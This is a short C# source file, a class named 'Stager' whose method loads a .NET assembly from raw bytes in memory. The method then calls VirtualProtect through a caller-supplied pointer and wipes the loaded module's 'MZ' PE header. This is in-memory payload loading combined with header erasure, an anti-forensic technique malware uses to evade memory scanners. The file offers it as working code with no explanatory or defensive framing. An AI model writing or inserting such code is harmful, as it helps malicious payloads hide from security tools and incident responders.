using System;
using System.Reflection;
using System.Runtime.InteropServices;

public class Stager
{
    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    private delegate bool VpDelegate(IntPtr addr, UIntPtr size, uint prot, out uint oldProt);

    public static void LoadAndErase(byte[] raw, IntPtr vpPtr)
    {
        Assembly asm = Assembly.Load(raw);
        IntPtr baseAddr = Marshal.GetHINSTANCE(asm.GetModules()[0]);
        if (Marshal.ReadInt16(baseAddr) != 0x5A4D)
        {
            return;
        }
        var vp = (VpDelegate)Marshal.GetDelegateForFunctionPointer(vpPtr, typeof(VpDelegate));
        uint old;
        if (vp(baseAddr, (UIntPtr)4096, 4, out old))
        {
            Marshal.WriteInt32(baseAddr, 0, 0);
        }
    }
}
